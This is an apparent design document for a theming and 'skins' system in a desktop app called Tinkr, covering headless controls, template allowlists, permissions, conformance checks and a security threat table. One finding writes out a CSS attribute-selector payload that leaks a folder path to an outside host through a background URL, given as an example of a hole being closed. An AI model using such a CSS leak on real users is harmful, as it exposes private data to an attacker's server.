# Skins: one source of truth for controls, and themes that can change the DOM

**Status:** design, 2026-12-13. The direction in §0.2 and the decisions in §10.3 (taken 2026-12-13) are approved. Everything else is a proposal until built. Proposed values (budgets, limits, names) are marked *proposed* and stay open until the prototype measures them.
**Checked against:** the `tinkr-icon-tabs` worktree, detached on 3.0.0 (`2a6b1a0`) plus the uncommitted 3.1.0 icon work (31 files, `git diff --stat`). `bun test test/kit test/version.test.ts test/help.test.ts`: 351 pass, 0 fail.
**Release:** all of it ships in **3.1.0**: the public skin API, control skins, the title bar, rail, composer and chat log views, and the protected cards (decision D3). Two things are left for later releases: panels other than the chat, and the dock. A prototype step inside the cycle still comes before any contract is published (§7).
**Trust model:** Tinkr is used by its author and a few people they trust, and plugins come only from people the user trusts. The safety measures here are aimed at **accidents** (a skin that hides a button or breaks the title bar), not at hostile plugins. Plugins run as code on the user's machine, and the docs and approval dialog say so plainly (§2.3).

---

## Summary

- **What a skin is.** Every control and every skinnable view is split into a **headless part** and a **skin**. The headless part, which Tinkr owns, handles state, keys, focus, ARIA, events, the "Controls show" setting and icon lookup, and it produces an immutable **view-model (VM)**. Each interactive element in the VM comes with a **bundle**: its attributes, plus handlers that Tinkr attaches by delegation. The skin owns the DOM and CSS. It places the bundles, but it cannot write ARIA, roles, tab stops or handlers itself. Tinkr's default looks are skins written the same way.
- **One renderer and one source.** There is a single runtime for skins: the kit's. Plugins (`api.components`), reply cards and Tinkr's own Vue views all reach it. Vue uses one generic `<Tk name="segmented" v-model>` adapter with generated types, plus one `IconButton.vue`. The icon, tone and label rules that are now written three times (kit, `chat/blocks/dom.ts`, Vue) live once in the headless layer.
- **Three layers.** (1) Tokens and CSS, which already exist. (2) Control skins, keyed by component id. (3) View skins for whole regions: the title bar, rail, composer, chat log, and later the dock. A view skin places Tinkr-owned subtrees through **ports**, which are stable elements it can position but not look inside.
- **Two ways to write a skin.** **Declarative templates** are data. They are parsed and rebuilt from an allowlist, the way `svgSanitize.ts` handles the svg card. They can be used in JSON themes and can't run code or load anything. **Render functions** are code, and need a new `"skins"` permission. Redrawing permission prompts and the Stop button also needs **`"skins:prompts"`** (decision D1). Plugins already run as trusted code in the app's own window (`api.ts:35`, `diskSource.ts:57`), so these permissions are consent and labelling, not a sandbox. What keeps prompts safe from a *buggy* skin is the same for both ways of writing one: Tinkr writes the action's word onto whichever button gets the action, and actions only work once the prompt is checked visible.
- **A skin can be just colours and CSS.** That replaces the reply cards' old colour "skins" (`api.chat.registerSkin`), which are removed (decision D6). Claude's `skin: <name>` line in a card becomes a request for a named skin on that one card.
- **Who turns a skin on.** Registering a skin does not activate it. What does, from strongest to weakest: the user's choice for a target, a plugin calling `api.skins.use`, and the theme in effect. A single control or card can also ask for a named skin itself. Each target has one skin at a time, and stacking is explicit (`<tk-base/>` draws the default inside a skin, and a code skin can mount any other registered skin, which is how a "random skins" theme works).
- **Conformance.** A structural check runs on every render: every required bundle is bound to the right kind of element, has an accessible name, and sits in VM order. Protected UI also gets a geometric check in the real page: visible, at least 24×24 px, uncovered, and readable. Its actions stay **disarmed** until the check passes. A failure falls back to the default skin, writes a Console line and appears in `plugin_status`.
- **What 3.1.0 ships**, in this order (§7):
  1. The foundations: the icon work already built; `IconButton.vue` with a test that fails on unnamed icon buttons (it has 4 real offenders to fix); the `<Tk>` Vue adapter; the headless split of `tk-segmented` and `tk-tabs`; the theme-CSS web address rule.
  2. A prototype gate on `tk-segmented`, the title bar, the Stop button and one deliberately strange theme ("Orrery", §9).
  3. The public skin API and control skins, with colour-only skins replacing card skins.
  4. The title bar and rail views.
  5. The composer, chat log and protected cards.
  6. Appearance "Skins" with previews.
- **Decisions** were taken on 2026-12-13 and are recorded in §10.3.

---

## 0. What I checked, and what changes the plan

### 0.1 Findings from the code

| # | Finding | Where | Consequence for this design |
|---|---|---|---|
| F1 | A component id belongs to whoever registers it first, and a second registration throws. Nothing can replace `tk-segmented` by name today. | `src/kit/registry.ts:156-157` | "Replacement by name" has to be a separate skin registry keyed by target id, not a re-registration. Logic is never replaced, only the skin (§1.7). |
| F2 | The kit already has composition: `extends` chains of up to 5, `ctx.base.create()`, merged props and parts. | `runtime.ts:85-89, 304-317`; `registry.ts:107-134` | Skin stacking copies this precedent but stays shallow, with one base: the default (§1.7). |
| F3 | Plugins are trusted code that runs in the app's own realm. The file says "isn't a security boundary". | `api.ts:35`; `diskSource.ts:57` (`import()` into the window) | Render functions can't be sandboxed in any meaningful way. With the trust model above that's acceptable: the checks target accidents, and they work the same for code skins and templates (§2.3). |
| F4 | There is no Content Security Policy, and theme CSS rewrites only `./` URLs, leaving other URLs alone. | `src-tauri/tauri.conf.json:16` (`"csp": null`); `theme/cssUrls.ts:6-18` | **Pre-existing:** a JSON theme's CSS can already leak attribute values to a server, for example `[title^="/home/a"] { background: url(https://x/?a) }` against `TitleBar.vue:127`, which puts the folder path in `title`. Closed in 3.1.0 (D2): theme CSS loads only its own files and the hosts it lists. |
| F5 | "Skin" is already a public word: `api.chat.registerSkin`, `SkinDefinition` (a card's colours and CSS), the `skin:` card line and `data-tk-skin`. It's used in `chat/blocks/styling.ts`, `cardHelp.ts`, `CardLooks.vue`, `chat/templates/frame.ts` and `chat/blocks/hover.ts`, but **by none of the user's plugins** (only the generated `tinkr-api.d.ts` and `CLAUDE.md` mention it). | `api.ts:2707-2729`; `chat/blocks/skins.ts` | Card skins are replaced by colour-only skins of the new kind (D6, §1.7). `registerSkin` stays one release as an alias. |
| F6 | There is already a "protected" list: `api.ui.modify` refuses `chat.permission` cards and anything holding a pending one. | `ui/modify.ts:10-20` | One list should serve both, so `offLimits` and skin conformance read a single `src/ui/protected.ts`. |
| F7 | Safe mode already shows the System theme with no see-through and unloads plugins on disk. | `stores/appearance.ts:168-175`; `SafeModeBar.vue` | "Skins are ignored in safe mode" comes almost free. The safe-mode bar only appears when skins are off, so it is never skinnable by construction. |
| F8 | Tinkr's Vue code uses **no** kit components. A search for `kit.create`, `components.create` and `<tk-` in `src/components` and `src/builtins` finds nothing. | grep | The adapter is new ground. Vue scoped CSS will not reach DOM that the kit renders (§6.1, a real migration cost). |
| F9 | There are 185 `tk-icon-button` class uses in 69 Vue files. Four buttons are named only by `title`, so the new "Controls show" CSS, which reads `aria-label`, gives them no label. | `git/GitPanel.vue:154, 167, 170, 173`; `styles/base.css:189-196` | These are the first real failures for the new name test. |
| F10 | The segmented and tabs work duplicates naming rules: `isIconOnly` appears twice, and `optionName` and `tabName` differ. Card buttons have a third path, `dom.ts` `icon()` and `iconButton()`, and AppIcon a fourth, `redrawn()`. | `segmented.ts:31-34`; `tabs.ts:35-38`; `chat/blocks/dom.ts`; `AppIcon.vue` | Concrete duplication that a shared `controlItems.ts` headless module removes in 3.1.0. |
| F11 | Each built-in panel is its own Vue app. | `builtins/vueMount.ts:10` | Skin state can't use Vue provide/inject across panels. It lives in a module singleton plus Pinia. |
| F12 | Panel content is a persistent element that is moved, never rebuilt, because moving it resets scrolling. | `CLAUDE.md` "Layout"; `PanelHost.vue` | Ports must be stable elements that a skin positions but never re-creates. Switching a dock skin moves them once, and that cost is accepted. |
| F13 | Tests run on happy-dom, which has no layout. | `test/dom.ts:1-4` | Structural conformance is a `bun test` check. Geometric conformance (size, covered, contrast) runs only in the page and in e2e. |
| F14 | The earlier theming principle was "one markup, with different UI styles made by themes". | The design notes before 3.1.0 | This design deliberately reverses that. The docs changed in the same pull request as the first skin code. |
| F15 | The title bar carries window-drag behaviour: Tauri's `data-tauri-drag-region="deep"`, or a mousedown handler on Windows. It hosts 10 child components and 2 menus. | `TitleBar.vue:43-47, 103, 121-154` | A view VM needs a required **drag bundle**, and complex children become ports. |

### 0.2 The agreed direction, and where I push back

The maintainer has already agreed to: headless parts plus skins; three layers; the two ways to write a skin; protected UI with conformance and fallback; skins off in safe mode; previews, budgets, versioned contracts and conformance tests; and migrating shell first, then chat, then panels, prototype first. I build on all of it. Where I found a real problem, I say so here:

1. **"Render functions sandboxed or permissioned."** They can only be permissioned (F3). A plugin without the permission can already draw a fake permission card with `document.body.append`. The permissions (`skins`, and `skins:prompts` for protected UI) are consent and labelling, not containment. Under the trust model that's enough. The protections that matter are the ones that catch a skin's *mistakes*, and they apply to code skins and templates alike (D1, §3.2).
2. **"A thin generated Vue adapter."** Generate the **types**, not the components. One generic runtime component (`Tk.vue`) plus a generated `TkProps` map gives type-checked props for `<Tk name="segmented">` with nothing to regenerate at runtime and no per-component SFC to drift (§6.1).
3. **"A theme is always one click from being turned off, even if its skin renders nothing usable."** A click needs a working control on screen, and a theme can't promise that about itself. I propose three guarantees together. Conformance catches a skin that "renders nothing" before it is used. A fixed set of **escape hatches** is never skinned: the command palette, the Appearance panel and Tinkr's own confirm dialogs. (The safe-mode bar needs no rule: it only shows while plugins and themes are off.) And the fixed shortcut `Ctrl+Alt+Shift+S` already exists (`safeMode.ts:9-30`). So it is one click whenever Tinkr shows its fallback notice, and one shortcut always. Decision D5.
4. **The prototype slice** should include one protected control. `tk-segmented` and the title bar prove the ordinary path, but the riskiest mechanism is arming a protected control only after conformance passes. The Stop button (`ComposerToolbar.vue:212`) is the smallest protected control, so I add it.
5. **"Every view is a view-model plus a skin."** I keep this rule for every view **when it becomes a skin target**. For the rest I apply only the cheap half now: new logic goes in composables and stores. Converting Settings to VM-plus-template before any theme wants to reshape it costs real time and gains nothing. The editor, terminal and markup canvas never become targets (§6.5).

---

## 1. Architecture

### 1.1 Layers

| Layer | What a theme changes | Owned by | Exists |
|---|---|---|---|
| 1. Tokens and CSS | Colours, shapes, fonts, icons by name, any CSS on parts | `ThemeDefinition.tokens/css/icons`, `api.styles`, `api.themes.override` | Yes. Icons are new in 3.1.0. |
| 2. Control skins | The DOM of one control kind everywhere it appears (segmented, tabs, switch, chip, icon button, section…), or only its colours and CSS (a colour-only skin, which also covers reply cards) | `ThemeDefinition.skins["tk-…"]`, `api.skins.register` | 3.1.0 |
| 3. View skins | The DOM of a region: title bar, rail, composer, chat log, protected cards; later individual panels and the dock | `ThemeDefinition.skins["view:…"]` | 3.1.0 (title bar, rail, composer and chat log experimental; protected cards stable) |

Each layer sits on the one below it. A view skin's template contains controls, which follow the control skins, and all of it is styled by layer 1.

### 1.2 Terms

- **Target:** what a skin draws. A component id (`tk-segmented`, `myplugin-gauge`) or a view id (`view:titlebar`).
- **Contract:** a target's VM type plus its required bundles, versioned as `tk-segmented@1` or `view:titlebar@0`. A `0` major is experimental.
- **Bundle:** a ready-made set of attributes and handlers for one interactive element.
- **Port:** a stable element holding a Tinkr-owned subtree (a plugin slot, a menu button, panel content) that a view skin positions but cannot see into.
- **Slot:** a component's place for the consumer's own elements, as today (`ComponentHandle.slot`).
- **Variant:** a named style a consumer asks for (`variant: 'underline'`), declared by the component and covered or not by a skin.
- **Protected target:** UI that must stay visible, labelled, focusable and uncovered (§3.2).

### 1.3 The headless part

These are public in 3.1.0, under `ComponentDefinition` and `api.skins`:

```ts
/** What an element must carry to work as a control. Written by the headless part, applied by the runtime. */
export interface Bundle {
  /** Unique within the control; becomes data-tk-key. Focus, patching and conformance find elements by it. */
  readonly key: string
  /** role, aria-*, tabindex, title, disabled, data-tk-part, data-tk-state, data-testid… null removes one. */
  readonly attrs: Readonly<Record<string, string | null>>
  /**
   * Handlers by DOM event. The runtime never attaches them per element: one delegated listener per
   * event type sits on the skin's root, finds the closest [data-tk-key] and calls the CURRENT bundle's
   * handler with (event, element). So re-rendering never rebinds, and a handler always sees fresh state.
   */
  readonly on: Readonly<Partial<Record<BundleEvent, (e: Event, el: HTMLElement) => void>>>
  /** What element the bundle must land on. 'button' = a <button>; 'focusable' = button or [tabindex]. */
  readonly needs: 'button' | 'focusable' | 'region' | 'any'
  /** A skin that doesn't place it fails conformance. */
  readonly required: boolean
  /** Protected actions only: text the runtime writes into the element. The skin can add icons, not words. */
  readonly text?: string
}
type BundleEvent = 'click' | 'dblclick' | 'keydown' | 'pointerdown' | 'mousedown' | 'focusin' | 'focusout' | 'input' | 'contextmenu'

/** A resolved icon: skins never look names up, so theme and plugin icons apply everywhere automatically. */
export interface IconRef { readonly d: string; readonly name?: string }

export interface ModelContext {
  /** As ComponentContext.emit today. */
  emit(event: string, detail?: unknown): void
  /** State changed: the runtime reads `vm` again on the next microtask (coalesced) and patches the skin. */
  changed(): void
  /** Focus the element carrying bundle `key` in whatever skin is drawn (roving tabindex, after a re-render). */
  focus(key: string): void
  /** The "Controls show" choice for this control: the nearest [data-tk-controls], else the setting. */
  labels(): 'icons' | 'both' | 'text'
  /** A name or path data → IconRef, following api.icons and the theme's icons (src/kit/icons.ts). */
  icon(value: unknown): IconRef | null
  readonly signal: AbortSignal
  onDispose(fn: () => void): void
  log(level: 'info' | 'warn' | 'error', message: string): void
}

export interface ModelInstance<VM> {
  /** The current snapshot. Immutable; unchanged sub-objects keep their identity (structural sharing). */
  readonly vm: VM
  update(next: Record<string, unknown>, prev: Record<string, unknown>): void
  dispose?(): void
}
```

**Snapshots, not reactive proxies.** This is a decision. A VM is a plain frozen object rebuilt on change, and any item that didn't change keeps its identity. I reject Vue's reactivity as the public contract (§10.2) for four reasons. Plugins and templates aren't Vue. CDP reads proxies as `{}` (`CLAUDE.md`, e2e notes). Snapshots can be serialized, which previews, fixtures and conformance tests need. And diffing by identity is cheap and predictable for templates.

**Why the runtime holds the element references.** The headless part never touches DOM except through `ctx.focus(key)`. Any skin, declarative or code, therefore gets keyboard behaviour for free. A skin also cannot break focus by forgetting a ref, because the bundle key is the ref.

**The segmented VM, contract `tk-segmented@1`.** This is a draft fixed by the prototype.

```ts
interface SegmentedVM {
  root: Bundle                 // role=radiogroup, aria-label, aria-disabled, data-tk-part; keydown (arrows, Home/End)
  size: 's' | 'm'
  iconPosition: 'start' | 'end'
  labels: 'icons' | 'both' | 'text'
  disabled: boolean
  count: number
  selectedIndex: number        // -1 when nothing is chosen
  options: readonly SegmentedOptionVM[]
}
interface SegmentedOptionVM {
  key: string                  // the option's value
  button: Bundle               // needs 'button'; role=radio, aria-checked, roving tabindex, title, aria-label when icon-only,
                               // data-tk-state, data-tone, data-icon, data-value, data-tk-part=component.tk-segmented.option; click
  label: string                // the words to show (for icon-only: the name, shown only when the user asks for names)
  name: string                 // accessible name
  icon: IconRef | null         // already the iconActive one while selected
  showIcon: boolean            // after "Controls show"
  showLabel: boolean
  tone: 'accent' | 'ok' | 'warn' | 'danger' | null
  selected: boolean
  disabled: boolean
}
```

All the rules now spread over `segmented.ts:21-49`, `tabs.ts:35-60` and the controls-show CSS (`segmented.ts` CSS, `base.css:189-196`) collapse into one pure function. It lives in `src/kit/model/items.ts` as `normalizeItems(raw, { idKey, iconPosition, labels, selected }) → ItemVM[]`, is shared by segmented, tabs, chips, card actions and `IconButton`, and is tested without a DOM.

### 1.4 Skins and the one renderer

```ts
export interface SkinContext<VM> {
  readonly h: ElementHelper            // as today (src/kit/h.ts): text only through textContent
  readonly svg: SvgHelper
  /** Apply a bundle to an element (attributes now; handlers are delegated). The only way a code skin binds. */
  bind(el: Element, bundle: Bundle): void
  /** Draw an IconRef as Tinkr's line icon (honours --tk-icon-stroke). */
  icon(ref: IconRef, className?: string): SVGElement
  /** A view's port, or a component's slot, by name: a stable element to place. */
  port(name: string): HTMLElement
  /** The skin this one stacks on (the default), to wrap or delegate to. */
  readonly base?: { mount(host: HTMLElement, vm: VM): SkinInstance<VM> }
  /**
   * Code skins only: another skin registered for the same target, by id ("orrery.ring"), or null if
   * there's none or its contract doesn't match. A "random skins" theme picks one here each time a
   * control first appears. It's checked by conformance like any skin.
   */
  skin(id: string): { mount(host: HTMLElement, vm: VM): SkinInstance<VM> } | null
  /** The ids of the skins registered for this target. */
  skins(): string[]
  readonly signal: AbortSignal
  frame(fn: () => void): () => void
  observeSize(el: Element, fn: (w: number, h: number) => void): void
}
export interface SkinInstance<VM> {
  /** The skin's root; the runtime puts the delegated listeners on it. */
  readonly el: HTMLElement
  update(vm: VM, prev: VM): void
  dispose?(): void
}
```

A **declarative** skin is compiled once into an object with this same interface (§2.1). A **code** skin implements `mount(host, vm, ctx) → SkinInstance` directly. The runtime treats both the same way, which is what lets the Vue adapter, reply cards and plugins share one implementation.

**Changes to the runtime** (`src/kit/runtime.ts`): `Binding.mount()` currently calls `create` (`runtime.ts:85-94`). For a definition with `model`, it will:

1. Call `model(props, modelCtx)`.
2. Pick the skin (§1.7).
3. Mount it.
4. Install one delegated listener per bundle event type on the skin's root.
5. Run the structural conformance check (§3.1), falling back to the default skin on failure.
6. Subscribe `ctx.changed()` to a microtask patch: `skin.update(model.vm, prevVm)`, then re-check (§3).

Definitions that only have `create` keep working unchanged. They can't be skinned, and `list_components` reports `skinnable: false`.

### 1.5 Views (layer 3)

A view is the same idea at region scale, with ports added:

```ts
/** Tinkr-only in v1: plugins draw their own panels with components, so they don't define views. */
interface ViewContract<VM> {
  id: `view:${string}`
  version: string                 // contract major.minor
  ports: readonly string[]        // stable elements the skin must place (each is required unless listed in optionalPorts)
  optionalPorts?: readonly string[]
  protected?: boolean             // see §3.2
  example: VM                     // fixture for previews, the Components-style gallery and conformance tests
}
```

On the Vue side a view is a **model composable** plus a host component:

```vue
<!-- TitleBar.vue after migration (3.1.0, step 4): logic in useTitleBarModel, markup in the skin -->
<script setup lang="ts">
const vm = useTitleBarModel()            // src/views/titlebar/model.ts: Pinia stores → TitleBarVM snapshot
</script>
<template>
  <SkinnedView view="view:titlebar" :vm="vm" v-slot="{ ports }">
    <Teleport :to="ports.collapsedRail"><CollapsedRailButtons /></Teleport>
    <Teleport :to="ports.run"><RunMenu /></Teleport>
    <Teleport :to="ports.actions"><ActionSlot slot-name="titlebar" /></Teleport>
    <Teleport :to="ports.layout"><LayoutMenu /></Teleport>
    <Teleport :to="ports.end"><PluginSlot name="titlebar.end" /></Teleport>
    <Teleport :to="ports.logoMark"><AppLogo /></Teleport>
  </SkinnedView>
</template>
```

`SkinnedView` creates the port elements **before** rendering its slot, so each `Teleport` target exists. They are plain `<div class="tk-port" data-tk-port="run" style="display:contents">` elements owned by the runtime. The skin decides where each one goes, and the runtime moves it there with `appendChild` only when the skin's structure changes, never on an ordinary patch. That is the F12 rule.

### 1.6 Slots, ports and variants

- **Slots** (components) and **ports** (views) are the same mechanism with different owners. A slot holds the *consumer's* elements, as `ComponentHandle.slot` does today (`runtime.ts:137-159`), including the stand-in boxes that survive a rebuild. A port holds *Tinkr's*. In templates both are written `<tk-port name="…"/>`. A skin that leaves out a required port fails conformance. Whatever is inside a port is outside the skin's reach for reading, and conformance verifies the skin hasn't moved or removed the port's children (a `MutationObserver` on ports, only in dev builds and conformance tests).
- **Variants** are declared by the component (`variants: ['pill', 'underline']`) and requested by a consumer prop (`variant`), and they become part of the contract. A skin lists the variants it draws (`variants: ['pill']`). If an instance asks for one the skin doesn't cover, that instance alone gets the default skin, with one Console note per skin. Existing token-driven layout switches become variants of the default skin of their view. For example, `--tk-nav: stacked | rail` (`layout/nav.ts`, `theme/apply.ts:190`) becomes a variant of `view:rail` that the token still chooses, so no current theme breaks.

### 1.7 Replacement by name, activation, precedence and stacking

**Registering offers a skin; it does not activate it.** That is the main difference from icons, where the newest set wins (`kit/icons.ts:65-69`). "Newest wins" works for a path string. For DOM it means two plugins fighting over the title bar depending on load order.

For each target, the skin used is the first that applies:

| # | Rule | Result |
|---|---|---|
| 1 | Safe mode is on, or the element is inside an escape hatch (`[data-tk-skins="off"]`: command palette, Appearance, core dialogs) | default |
| 2 | This target failed conformance three times this session with this skin | default, plus a notice |
| 3 | The skin's contract major doesn't match the target's | default, plus a Console line |
| 4 | The instance asks for a named skin itself: the `skin` prop of a component, or a reply card's `skin: <name>` line. An unknown name is ignored. | that skin, for that instance only |
| 5 | The user picked a skin for this target (`appearance.skins`, e.g. `{ "tk-segmented": "orrery.ring" }` or `"default"`). A plugin's `api.skins.use(target, id)` writes the same setting, as if the user had picked it: the latest call wins, and each one is logged in the Console. | that skin |
| 6 | The **theme in effect** (scoped themes included, `theme/scoped.ts`) names one in `skins[target]`. A theme plugin can change this at any time with its handle's `set`. | that skin |
| 7 | otherwise | default |

The instance-level rules then apply: an uncovered variant or a failed check falls back to the default for that instance.

**Overrides, where possible** (D4): the user overrides the theme per target in Appearance, and a plugin can override both with `api.skins.use`. Rules 1–3 are the only ones nothing can override, because they are how a broken look gets out of the way.

**Colour-only skins** (D6). A skin may have no `template` or `mount`, only `colors` (the card skins' set: surface, surface2, border, text, muted, accent, ok, warn, danger, chart1–8), `font`, `scheme` and `css`. It sets those tokens on the instance's root and adds its CSS, scoped to that root, on top of whatever skin draws the DOM. This is exactly what `api.chat.registerSkin` did for cards (`chat/blocks/skins.ts:14-49`), generalised to every target. Reply cards become target `card:<kind>` (for example `card:chart`), or `card:*` for all cards, for colour-only skins. Their DOM isn't skinnable in 3.1.0, because the cards have no view-models yet. `registerSkin` stays one release as an alias that registers a colour-only skin for `card:*`, and the `skin: <name>` line resolves through rule 4.

**Stacking** is explicit and one level deep. A skin may declare `base: true` and use `<tk-base/>` (template) or `ctx.base.mount(...)` (code) to draw the default skin within its own DOM. This is how a skin decorates instead of replacing, or delegates in a case it doesn't handle (Orrery's ring hands more than 8 options to the default; see §9). A code skin can also hand an instance to another registered skin (`ctx.skin(id)`), which can't hand it on again, so delegation is at most two deep. Deeper automatic chains between plugin skins are not supported. Two plugins' skins composing on the same target is the kind of combination nobody can test, and the kit's 5-deep `extends` limit (`registry.ts:47`) exists for components, where the provider owns the logic. Layer 1 still stacks as it does today: theme CSS, then plugin `api.styles`, then token overrides.

**CSS layers.** Default skins' CSS stays in `@layer tinkr-components` (`runtime.ts:390`). Theme and plugin skin CSS go in a new `@layer tinkr-skins` above it. Unlayered theme CSS and `api.styles` still win over both, which keeps the promise in `StylesApi.add` that plugin CSS "beats Tinkr's own styles however simple the selector is" (`api.ts:643-650`).

**Parts survive every skin.** Bundles carry `data-tk-part`, so `[data-tk-part~="component.tk-segmented.option"]` matches under any skin. The parts contract (`ui/parts.ts`) does not fork per skin, and layer-1 theming keeps working on top of a layer-2 skin.

---

## 2. The two ways to write a skin

### 2.1 Declarative templates (JSON themes, user themes, and Tinkr's own defaults)

**Form.** An HTML-like string, or a file next to the theme (`templateFile`, like `cssFile`). It is read by a small scanner that builds a tree and then **rebuilds** it from an allowlist. Nothing in the source is passed to `innerHTML`. This copies the approach of `chat/blocks/svgSanitize.ts:1-8`, which is already reviewed and tested. The parser has no DOM (`src/kit/skin/template/parse.ts`) and is tested directly.

**Elements allowed:**

| Kind | Elements |
|---|---|
| Layout | `div span p header footer nav section article h1–h6 ul ol li hr` (`article` and the headings added in step 5, so Tinkr's own message rows and welcome can be templates) |
| Text | `strong em small kbd` |
| Interactive (bundle targets only) | `button`. Other interactive kinds are drawn by bundles that need `focusable`, on a `div` or `span`, which gets its `tabindex` from the bundle. |
| Drawing | The svg card's set: `svg g path rect circle ellipse line polyline polygon text tspan defs linearGradient radialGradient stop clipPath title desc` (`svgSanitize.ts:14`). `use` and `marker` are left out. |
| Tinkr | `<tk-icon tk-bind="…">` (draws an `IconRef`), `<tk-port name>`, `<tk-base>`, `<tk-text tk-bind="…">` (a VM string, where an element is needed) |

Never allowed: `a img picture video audio iframe object embed input textarea select form label script style link meta base template slot foreignObject image use`. Every input is a port, so the composer's input stays Tinkr's. Links aren't needed: navigation is a bundle handler.

**Attributes allowed:**

| Attribute | Rule |
|---|---|
| `class` | Class names (`[A-Za-z_-][\w-]*`), at most 8 |
| `data-*` (static) | Name `[a-z0-9-]{1,30}`, value at most 60 chars, no `:` or `(`. `data-tk-*` is reserved and refused. |
| `aria-hidden` | `"true"` only, for decoration |
| `role` | `presentation` or `none` only. Every meaningful role comes from a bundle. |
| `style` | **Custom properties only** (`--x: value`). The value is a number, length, percentage, angle, colour, or `var(--tk-…)`. No `url(`, no `image-set(`, no `expression`. |
| svg presentation attributes | The svg card's typed allowlist (`svgSanitize.ts:22-46`), minus `href` |
| SVG `aria-label` | Refused. Names come from bundles. |

So **a template cannot write** `id`, `title`, `tabindex`, `aria-label`, `aria-*` state, `role` (other than presentation), `disabled`, `on*`, `href`, `src` or `style` with real properties. Everything that carries meaning to the user or to assistive technology comes from the VM.

**Bindings.** A deliberately tiny grammar, parsed into an AST and never evaluated as JavaScript:

| Syntax | Meaning |
|---|---|
| `{{ path }}` | Text from the VM (always `textContent`) |
| `tk-bind="path"` | Apply a bundle here. On `<tk-icon>`, draw an `IconRef`. On `<tk-text>`, write a string. |
| `tk-for="item in path"` | Repeat, keyed by `item.key` (falls back to the index). `$index` and `$count` are in scope. |
| `tk-if="cond"` / `tk-else` | `cond` is `path`, `!path`, or `path OP literal`, where OP is `== != < <= > >=` and the literal is a number, `'string'`, `true`, `false` or `null` |
| `tk-attr:data-x="path"` | A `data-*` attribute from the VM (same value rules as static) |
| `tk-class:name="cond"` | Toggle a class |
| `tk-style:--var="path"` | A custom property from a VM number or a whitelisted string (numbers come out as unitless numbers) |

Paths are dotted identifiers (`opt.button`, `folder.name`). A path that isn't in the contract's schema is a **compile error** with the line and column. Templates are checked against the target's VM type when they are registered, not when they render.

**CSS.** A skin's CSS goes in `@layer tinkr-skins`, scoped to the skin's root with `@scope (.tk-skin-<id>)`. That needs Chromium 118 or later (WebView2) and Safari 17.4 or later; **which WebKitGTK release has it is not verified**: if `@scope` isn't there, prefix every selector at compile time. It follows the same `url()` rule as theme CSS (D2): files in the theme's own folder (`./`), plus hosts the theme lists in `"remote"`. Static attributes and bindings in templates never take a URL at all.

**Limits** (*proposed*, the same order of size as the svg card at 20,000 chars and 300 elements): 20,000 chars and 400 template elements per skin, nesting depth 32, 2,000 rendered nodes per instance for views (20,000 for the chat log, counted per row template), 200 chars of static text per template, and **no static text in protected templates** (§3.2).

**Precompiled.** A theme's templates compile when the theme loads. A failure refuses that skin, with the line and column in the Console and in the Appearance card's error. Nothing reaches the page until compilation succeeds.

### 2.2 Render functions (theme plugins and skin plugins)

```ts
api.skins.register({
  target: 'tk-segmented', contract: '1', name: 'ring',       // id "orrery.ring"
  variants: ['default'], base: true,
  css: ringCss,
  mount(host, vm, ctx) {
    const root = ctx.h('div.orr-ring'); ctx.bind(root, vm.root)
    // ... build, keep references by key, return { el: root, update(vm, prev) { ... } }
  },
})
```

- This needs `"permissions": ["skins"]`. The approval dialog says "Redraws parts of Tinkr's window".
- **Protected targets** (permission, plan, question and start-chat cards, the Stop button) also need **`"skins:prompts"`** (D1). The approval dialog adds "…including the cards where Claude asks your permission". Without it, `register` throws "permission prompts and the Stop button need the skins:prompts permission". Templates need no permission, because a template can't run code.
- The runtime measures every `mount` and `update` (§5) and applies conformance after each.
- Text still goes through `ctx.h` (`textContent`), and `ctx.bind` is the only supported way to attach behaviour. On a protected action, `ctx.bind` also writes the action's word (`Bundle.text`), as it does for templates. A code skin *can* bypass all of this, because it is code. Conformance catches the effects that matter (a bundle attribute overwritten, a missing name, a changed action word), and on protected cards it keeps watching while the card is pending (§3.2). That catches mistakes, not deliberate tricks, which matches the trust model.

### 2.3 Security analysis

**Trust model (decided 2026-12-13).** Tinkr's users install plugins and themes only from people they trust, and plugins are code that runs on the user's machine. Tinkr does what it reasonably can with permissions, and **says plainly** that a plugin from someone you don't trust is dangerous. The approval dialog gets the line "Plugins run as code on your computer. Only install ones from people you trust." `docs/plugins.md` and the plugin guide get the same warning. Malware in a plugin is the plugin author's doing, not something Tinkr can prevent.

So the main thing designed against is a **buggy** skin: a template or code skin that hides, shrinks, mislabels or breaks something by mistake. The table below still records what a hostile skin could do. That shows where the guarantees are real (templates, which are data) and where they rest on trust (code). A theme can be a JSON theme in `~/.config/tinkr/themes`, a theme-only plugin with JSON `themes`, or a code plugin. The first two are data. The third is trusted code (F3).

| Threat | Declarative template | Render function / code plugin |
|---|---|---|
| **Run code** | Impossible. No script elements, no `on*` attributes, no URL-bearing attributes, no expression evaluator. Handlers exist only inside bundles, which the template can place but not define. | It *is* code. It needs plugin approval plus `"skins"`. Not a boundary (api.ts:35), the same as every plugin today. |
| **Leak data to the network** | No element or attribute can name a URL. Theme and skin CSS load only the theme's own files and the hosts it lists in `"remote"`, which the user sees when first picking the theme (D2). The check is on the host a URL actually resolves to, so an unlisted host can't be reached by spelling a URL oddly. A theme can still list a misleadingly named host, which is why the list is shown. A template sees only its target's VM, and **VM contracts never contain secrets** (paths and titles are already on screen, nothing else). | It can `fetch` anyway. Out of scope, the same as today. |
| **Read what's on screen** | Only its own VM. `tk-text` and `{{ }}` write text, they never read it. Port contents are invisible (a template has no way to read the DOM). | It can read the DOM. Out of scope. |
| **Disguise a permission prompt** | Protected templates have no static text, so every word comes from the VM. **Action text is written by the runtime from the bundle** (`Bundle.text`), so "Allow" can't be put on the Deny bundle's element: the label goes wherever that bundle goes. The verb and the detail (command or path) are required bundles whose text must appear in full (§3.2). Actions stay disarmed until geometry passes. | Allowed with `skins:prompts` (D1). `ctx.bind` writes the action word, and a watch while the card is pending re-checks after every change, so a *mistake* can't leave Deny wearing "Allow" or a hidden detail clickable. Deliberate tricks are possible, as with any code (trust model). |
| **Fake a prompt elsewhere** | A non-protected template can print up to 200 chars of static text, such as "Allow?", next to a button bound to, say, the search bundle. Clicking it runs only that bundle's action (it opens the palette). A spoof can mislead, but it cannot grant anything. I accept this: decoration needs some static text. | As today. |
| **Hide or cover protected UI** | Caught by the geometric check (§3.2), whether a skin or layer-1 CSS does it. **Residual:** a visual cover with `pointer-events: none` passes hit-testing (`elementFromPoint` skips it). §3.2 explains what is checked instead and what still isn't. | Same check. Residual as stated. |
| **Steal focus or keys** | Templates have no handlers. The safe-mode shortcut is a capture listener added before plugins load (`safeMode.ts:16-30`). | As today. |
